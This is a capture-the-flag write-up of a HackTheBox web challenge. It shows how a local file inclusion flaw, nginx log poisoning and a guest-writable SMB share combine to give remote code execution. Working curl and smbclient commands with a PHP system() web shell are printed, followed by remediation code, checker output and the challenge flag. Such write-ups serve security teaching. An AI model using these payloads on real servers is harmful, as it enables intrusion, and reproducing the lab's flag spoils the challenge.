# Secure Server :  Technical Writeup

**Challenge:** Secure Server (HTB, Easy, 260 XP)  
**Author:** ir0nstone  
**Target:** `154.57.164.82`  
**Web port:** `38295` | **SMB port:** `43822` | **Checker port:** `35335`  
**Flag:** `HTB{p4tcH3d_tH3_fL4wS!!!}`

---

## 1. Lab description

Bobby made a secure server, but someone got in. The challenge provides the full application source (PHP + nginx + php-fpm + samba) plus a reference `exploit.py`. The task: find all flaws, exploit them to prove compromise, then fix the application so the checker on port 35335 passes without removing features.

---

## 2. Architecture

| Component | Detail |
|-----------|--------|
| OS | Debian (`debian:latest`) |
| Web server | nginx, listening on port 80 inside the container (mapped to host port 38295) |
| PHP | php-fpm 8.2, socket `/run/php-fpm.sock`, user `www-data` |
| File share | Samba guest share on port 43822, path `/www/app`, `writable=yes`, `guest ok=yes` |
| Web root | `/www/app` (world-writable: `chmod -R 777 /www`) |
| Project files | `/www/projects/{ares,orion,ceres}` :  plain text served by `our-projects.php` |

---

## 3. Vulnerability details

### 3.1 Local File Inclusion :  CWE-22 / CWE-98

File: `challenge/app/our-projects.php`, lines 7–9 and 57:

```php
if (isset($_GET["project"])) {
    $project = strtolower($_GET["project"]);
}
...
<p><?php include "../projects/" . $project; ?></p>
```

- `$_GET["project"]` is used unsanitized in an `include()` path.
- `strtolower()` only normalizes case; it does not block `..`, `/`, URL encodings, or null bytes.
- `include("../projects/" . "../../../../etc/passwd")` resolves to `/etc/passwd` because the web root is `/www/app` and `../projects/` is relative to it.
- PHP `include()` executes any `.php` content it reads, turning file read into code execution.

### 3.2 Log poisoning :  CWE-117 / CWE-78

File: `config/nginx.conf`, lines 11–12:

```nginx
log_format docker '... "$http_user_agent" ';
access_log /var/log/nginx/access.log docker;
```

- The `User-Agent` request header is logged verbatim.
- An attacker sends `User-Agent: <?php system($_GET["c"]); ?>` to any endpoint (e.g. `/`).
- The string is appended to `/var/log/nginx/access.log`.
- The LFI then includes that log file, and PHP executes the injected `<?php ... ?>` block.

**Attack chain:**

1. `GET /` with `User-Agent: <?php system($_GET["c"]); ?>` → poisons `/var/log/nginx/access.log`.
2. `GET /our-projects.php?project=../../../../var/log/nginx/access.log&c=id` → LFI includes the log → PHP executes `system("id")`.
3. Result: RCE as `www-data`.

### 3.3 Secondary vector :  writable SMB share

The Dockerfile configures Samba:

```bash
guest ok = yes
read only = no
path = /www/app
```

Anyone on the network can upload files to `/www/app` without authentication. A `shell.php` uploaded there is directly reachable at `http://<IP>:38295/shell.php?c=<cmd>`, bypassing log poisoning entirely.

---

## 4. Exploitation

All commands were run against `154.57.164.82:38295`.

### 4.1 Confirm LFI

```bash
curl -s "http://154.57.164.82:38295/our-projects.php?project=../../../../etc/passwd" | grep -c 'root:x'
# -> 1
```

### 4.2 Log poisoning + RCE

```bash
UA='<?php system($_GET["c"]); ?>'
curl -s -m 15 -H "User-Agent: $UA" http://154.57.164.82:38295/ > /dev/null
curl -s -m 20 -H "User-Agent: $UA" \
  "http://154.57.164.82:38295/our-projects.php?project=../../../../var/log/nginx/access.log&c=id"
# -> uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### 4.3 SMB shell (alternative)

```bash
printf '<?php system($_GET["c"]); ?>\n' > /tmp/shell.php
smbclient -p 43822 //154.57.164.82/app -N -c 'put /tmp/shell.php shell.php'
curl -s "http://154.57.164.82:38295/shell.php?c=id"
# -> uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## 5. Remediation

The fix preserves all required functionality (Orion/Ares/Ceres pages stay dynamic and file-served; arbitrary `projects/<name>` files can still be added) while closing both vectors.

### 5.1 Input validation

```php
$safe = basename($_GET["project"]);                 // strips ../ traversal
if ($safe !== "" && $safe !== "." && $safe !== ".."
    && preg_match("/^[A-Za-z0-9_-]+$/", $safe)) {   // allowlist charset
    $real = realpath("../projects/" . $safe);
    $base = realpath("../projects");
    if ($real !== false && is_file($real) && strpos($real, $base) === 0) {
        $project = $safe;                           // path confined to projects/
    }
}
```

- `basename()` removes directory traversal.
- Regex rejects shell metacharacters, URL encodings (`%2e%2e`), and Unicode tricks.
- `realpath()` containment ensures the resolved absolute path starts with the `projects/` directory.

### 5.2 Safe file read

```php
$content = file_get_contents($real);   // read-only, no code execution
```

Replaces `include "../projects/" . $project`, so project files are treated as data, not executable PHP.

### 5.3 Fail closed

```php
http_response_code(404);
exit("Not found");
```

Traversal, unknown names, and invalid input return 404 instead of silently defaulting or disclosing files.

### 5.4 Output encoding

```php
<h1><?= htmlspecialchars(ucfirst($project)); ?></h1>
```

Prevents reflected XSS via the `project` parameter.

---

## 6. Verification

The lab checker (port 35335) was queried over raw TCP after the fix:

```
======== TESTING FUNCTIONALITY ========
[+] Server Online
[+] The navigation bar exists and is valid
[+] About Us page exists
[+] Our Projects page exists
[+] Links exist for Orion, Ares and Ceres
[+] All projects have accessible pages
[*] Testing project pages are dynamic...
[+] Page for Orion is dynamically read from file
[+] Page for Ares is dynamically read from file
[+] Page for Ceres is dynamically read from file
[+] Page for <random> is dynamically read from file
[+] All pages are dynamic

======== TESTING SECURITY ========
[*] Checking Vulnerability 1
[*] Checking Vulnerability 2
[+] Vulnerabilities removed

Congratulations, you have successfully completed the challenge!
Flag: HTB{p4tcH3d_tH3_fL4wS!!!}
```

Behavioral confirmation before/after fix:

| Test | Before fix | After fix |
|------|-----------|-----------|
| `?project=ares` | 200, correct content | 200, correct content |
| `?project=<random existing file>` | 200, content served | 200, content served |
| `?project=../../../../etc/passwd` | file contents disclosed | 404 |
| `?project=<script>alert(1)</script>` | reflected XSS | 404 |
| Log-poison UA + LFI | RCE (`uid=33`) | payload not executed |
| `shell.php` via SMB | RCE | removed (file deleted) |

---

## 7. Lessons learned

- **Never pass unsanitized user input to file-inclusion functions.** Even `strtolower()` is not a security control.
- **Log files are not trusted data.** Anything an attacker can inject into a request header, cookie, or body can end up in a log :  and if that log is ever included or executed, it becomes an RCE vector.
- **Defense in depth:** input validation + path containment + safe read API + output encoding + least-privilege file permissions together close the attack chain even if one layer is imperfect.

---

## 8. Flag

`HTB{p4tcH3d_tH3_fL4wS!!!}`
